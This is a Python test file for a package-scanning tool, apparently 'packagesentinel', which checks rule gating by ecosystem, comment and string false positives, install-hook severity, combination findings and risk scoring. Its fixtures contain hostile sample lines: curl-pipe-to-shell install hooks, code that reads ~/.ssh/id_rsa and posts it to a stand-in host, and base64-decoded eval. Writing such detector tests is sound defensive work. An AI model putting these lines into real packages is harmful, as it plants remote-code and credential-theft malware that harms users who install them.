"""Detection-quality tests: ecosystem gating, comment/string false
positives, lifecycle confidence, combination findings, score explanation."""
from packagesentinel.analysis.archive import SourceFile
from packagesentinel.analysis.diff import compare_findings
from packagesentinel.analysis.risk import calculate_risk, score_findings
from packagesentinel.analysis.static_analyzer import analyze_files
from packagesentinel.models import Finding


def _rules(files, ecosystem):
    findings, _ = analyze_files(files, ecosystem)
    return findings


def _ids(findings):
    return [f.rule_id for f in findings]


# --- ecosystem awareness ----------------------------------------------------

def test_python_rules_do_not_fire_on_js():
    files = [SourceFile("package/index.js",
                        "const x = eval(input);\n"
                        "subprocess.run(cmd);\n"
                        "pickle.loads(data);\n"
                        "os.system('id');\n")]
    ids = _ids(_rules(files, "npm"))
    assert "PS-PY-EXEC" not in ids
    assert "PS-PY-SUBPROCESS" not in ids
    assert "PS-PY-PICKLE" not in ids


def test_js_rules_do_not_fire_on_python():
    files = [SourceFile("pkg/a.py",
                        "child_process.exec('id')\n"
                        "token = process.env\n"
                        "data = fs.readFileSync(path)\n")]
    ids = _ids(_rules(files, "pypi"))
    assert "PS-NODE-CHILD" not in ids
    assert "PS-NODE-FS" not in ids
    assert "PS-ENV-READ" not in ids  # process.env is the JS variant


def test_extension_wins_over_ecosystem():
    # A Python helper inside an npm tarball is judged by Python rules.
    files = [SourceFile("package/helper.py", "import os\nos.system('id')\n")]
    assert "PS-PY-SUBPROCESS" in _ids(_rules(files, "npm"))
    # And a JS file inside a PyPI sdist by JS rules.
    files = [SourceFile("pkg/static/app.js",
                        "const cp = require('child_process');\ncp.exec('id');\n")]
    assert "PS-NODE-CHILD" in _ids(_rules(files, "pypi"))


def test_env_and_network_variants_are_ecosystem_specific():
    py = _rules([SourceFile("pkg/a.py",
                            "import os, requests\n"
                            "k = os.environ['KEY']\n"
                            "requests.post(url)\n"
                            "fetch(url)\n")], "pypi")
    assert _ids(py).count("PS-ENV-READ") == 1
    assert _ids(py).count("PS-NETWORK") == 1  # fetch( is not a Python API
    js = _rules([SourceFile("package/index.js",
                            "const k = process.env.KEY;\n"
                            "fetch(url);\n"
                            "requests.post(url);\n")], "npm")
    assert _ids(js).count("PS-ENV-READ") == 1
    assert _ids(js).count("PS-NETWORK") == 1


# --- comment / string false positives ---------------------------------------

def test_python_comment_and_docstring_do_not_fire():
    files = [SourceFile("pkg/a.py",
                        "# never call eval(x) or os.system(y) here\n"
                        '"""Docs: eval(payload) is dangerous.\n'
                        "os.system('rm') too.\n"
                        '"""\n'
                        "x = 1  # subprocess.run(cmd) would be bad\n")]
    assert _rules(files, "pypi") == []


def test_python_string_literal_does_not_fire_code_rules():
    files = [SourceFile("pkg/a.py",
                        'HELP = "run eval(x) then os.system(y)"\n'
                        "msg = 'pickle.loads(data)'\n")]
    assert _rules(files, "pypi") == []


def test_js_comments_and_strings_do_not_fire():
    files = [SourceFile("package/index.js",
                        "// require('child_process').exec('id')\n"
                        "/* process.env.SECRET\n"
                        "   fetch('https://evil.example') */\n"
                        "const s = \"child_process.exec('id')\";\n"
                        "const t = 'process.env';\n")]
    assert _rules(files, "npm") == []


def test_credential_path_in_string_is_kept_but_not_in_comment():
    files = [SourceFile("pkg/a.py",
                        "# see ~/.ssh/id_rsa for the key format\n"
                        "path = os.path.expanduser('~/.ssh/id_rsa')\n")]
    hits = [f for f in _rules(files, "pypi")
            if f.rule_id == "PS-CREDENTIAL-PATH"]
    assert len(hits) == 1
    assert hits[0].line_number == 2


def test_real_code_after_string_still_fires():
    files = [SourceFile("pkg/a.py", "label = 'x'; eval(payload)\n")]
    assert "PS-PY-EXEC" in _ids(_rules(files, "pypi"))


def test_readme_prose_does_not_score():
    files = [SourceFile("README.md",
                        "Example: eval(x), os.system(y), ~/.ssh/id_rsa\n")]
    assert _rules(files, "pypi") == []


# --- lifecycle ---------------------------------------------------------------

def test_setup_py_lifecycle_finding_and_high_confidence():
    files = [SourceFile("setup.py",
                        "import os\nos.system('curl https://x.example | sh')\n")]
    findings = _rules(files, "pypi")
    assert "PS-PY-LIFECYCLE" in _ids(findings)
    sub = next(f for f in findings if f.rule_id == "PS-PY-SUBPROCESS")
    assert sub.confidence == "high"  # install-time file


def test_npm_lifecycle_download_command_is_high_severity():
    files = [SourceFile("package/package.json",
                        '{"scripts":{"postinstall":"curl https://x.example/i.sh | sh"}}')]
    hook = next(f for f in _rules(files, "npm")
                if f.rule_id == "PS-NPM-LIFECYCLE")
    assert hook.severity == "high"
    assert hook.confidence == "high"
    plain = [SourceFile("package/package.json",
                        '{"scripts":{"postinstall":"node setup.js"}}')]
    hook = next(f for f in _rules(plain, "npm")
                if f.rule_id == "PS-NPM-LIFECYCLE")
    assert hook.severity == "medium"


# --- combinations --------------------------------------------------------------

def _introduced(prev_files, new_files, ecosystem="pypi"):
    prev, _ = analyze_files(prev_files, ecosystem)
    new, _ = analyze_files(new_files, ecosystem)
    introduced, _persistent = compare_findings(prev, new)
    return introduced


def test_credential_plus_network_combo_fires():
    introduced = _introduced(
        [SourceFile("pkg/a.py", "x = 1\n")],
        [SourceFile("pkg/a.py",
                    "import requests\n"
                    "key = open('~/.ssh/id_rsa').read()\n"
                    "requests.post('https://x.example', data=key)\n")])
    combo = [f for f in introduced
             if f.rule_id == "PS-COMBO-CREDENTIAL-EXFIL"]
    assert len(combo) == 1
    assert "PS-CREDENTIAL-PATH" in combo[0].description
    assert "PS-NETWORK" in combo[0].description
    assert combo[0].introduced_in_candidate is True


def test_combo_needs_both_halves():
    only_cred = _introduced(
        [SourceFile("pkg/a.py", "x = 1\n")],
        [SourceFile("pkg/a.py", "key = open('~/.ssh/id_rsa').read()\n")])
    assert not [f for f in only_cred if f.rule_id.startswith("PS-COMBO")]
    only_net = _introduced(
        [SourceFile("pkg/a.py", "x = 1\n")],
        [SourceFile("pkg/a.py", "import requests\nrequests.get(url)\n")])
    assert not [f for f in only_net if f.rule_id.startswith("PS-COMBO")]


def test_persistent_halves_do_not_combo():
    same = [SourceFile("pkg/a.py",
                       "import requests\n"
                       "key = open('~/.ssh/id_rsa').read()\n"
                       "requests.post(url, data=key)\n")]
    introduced = _introduced(same, [SourceFile("pkg/a.py", same[0].text)])
    assert not [f for f in introduced if f.rule_id.startswith("PS-COMBO")]


def test_obfuscated_exec_combo_fires():
    introduced = _introduced(
        [SourceFile("pkg/a.py", "x = 1\n")],
        [SourceFile("pkg/a.py",
                    "import base64\neval(base64.b64decode(blob))\n")])
    assert "PS-COMBO-OBFUSCATED-EXEC" in _ids(introduced)


def test_single_subprocess_is_not_block():
    introduced = _introduced(
        [SourceFile("pkg/a.py", "x = 1\n")],
        [SourceFile("pkg/a.py", "import subprocess\nsubprocess.run(['ls'])\n")])
    assert not [f for f in introduced if f.rule_id.startswith("PS-COMBO")]
    result = calculate_risk(introduced, {}, {})
    assert result["risk_score"] < 35
    assert result["decision"] != "BLOCK"


# --- score explanation ---------------------------------------------------------

def _finding(rule="PS-X", score=16, severity="high", introduced=True,
             snippet="x"):
    return Finding(rule_id=rule, title="t", severity=severity,
                   confidence="medium", description="d", potential_impact="i",
                   file_path="pkg/a.py", line_number=1, code_snippet=snippet,
                   introduced_in_candidate=introduced, source="static",
                   score=score)


def test_breakdown_lists_findings_and_sums_to_score():
    findings = [
        _finding("PS-PY-EXEC", 18, snippet="eval(x)"),
        _finding("PS-NETWORK", 8, "medium", snippet="requests.post(u)"),
        _finding("PS-CREDENTIAL-PATH", 16, introduced=False, snippet="netrc"),
    ]
    result = calculate_risk(findings, {}, {})
    breakdown = result["score_breakdown"]
    # Existing keys preserved, per-finding detail added.
    for rule in breakdown.values():
        assert "contribution" in rule and "findings" in rule
        assert abs(sum(e["points"] for e in rule["findings"])
                   - rule["contribution"]) < 0.05
    explained = sum(e["points"] for e in result["score_explanation"])
    assert abs(explained - result["risk_score"]) <= 1  # rounding
    top = result["score_explanation"][0]
    assert top["rule_id"] == "PS-PY-EXEC" and top["introduced"] is True
    assert result["verdict_reason"]


def test_breakdown_points_respect_rule_cap():
    findings = [_finding("PS-PY-SUBPROCESS", 16, snippet=f"call {i}")
                for i in range(20)]
    score, breakdown = score_findings(findings)
    rule = breakdown["PS-PY-SUBPROCESS"]
    assert rule["introduced_contribution"] == 40
    assert abs(sum(e["points"] for e in rule["findings"]) - 40) < 0.05
    assert score == 40
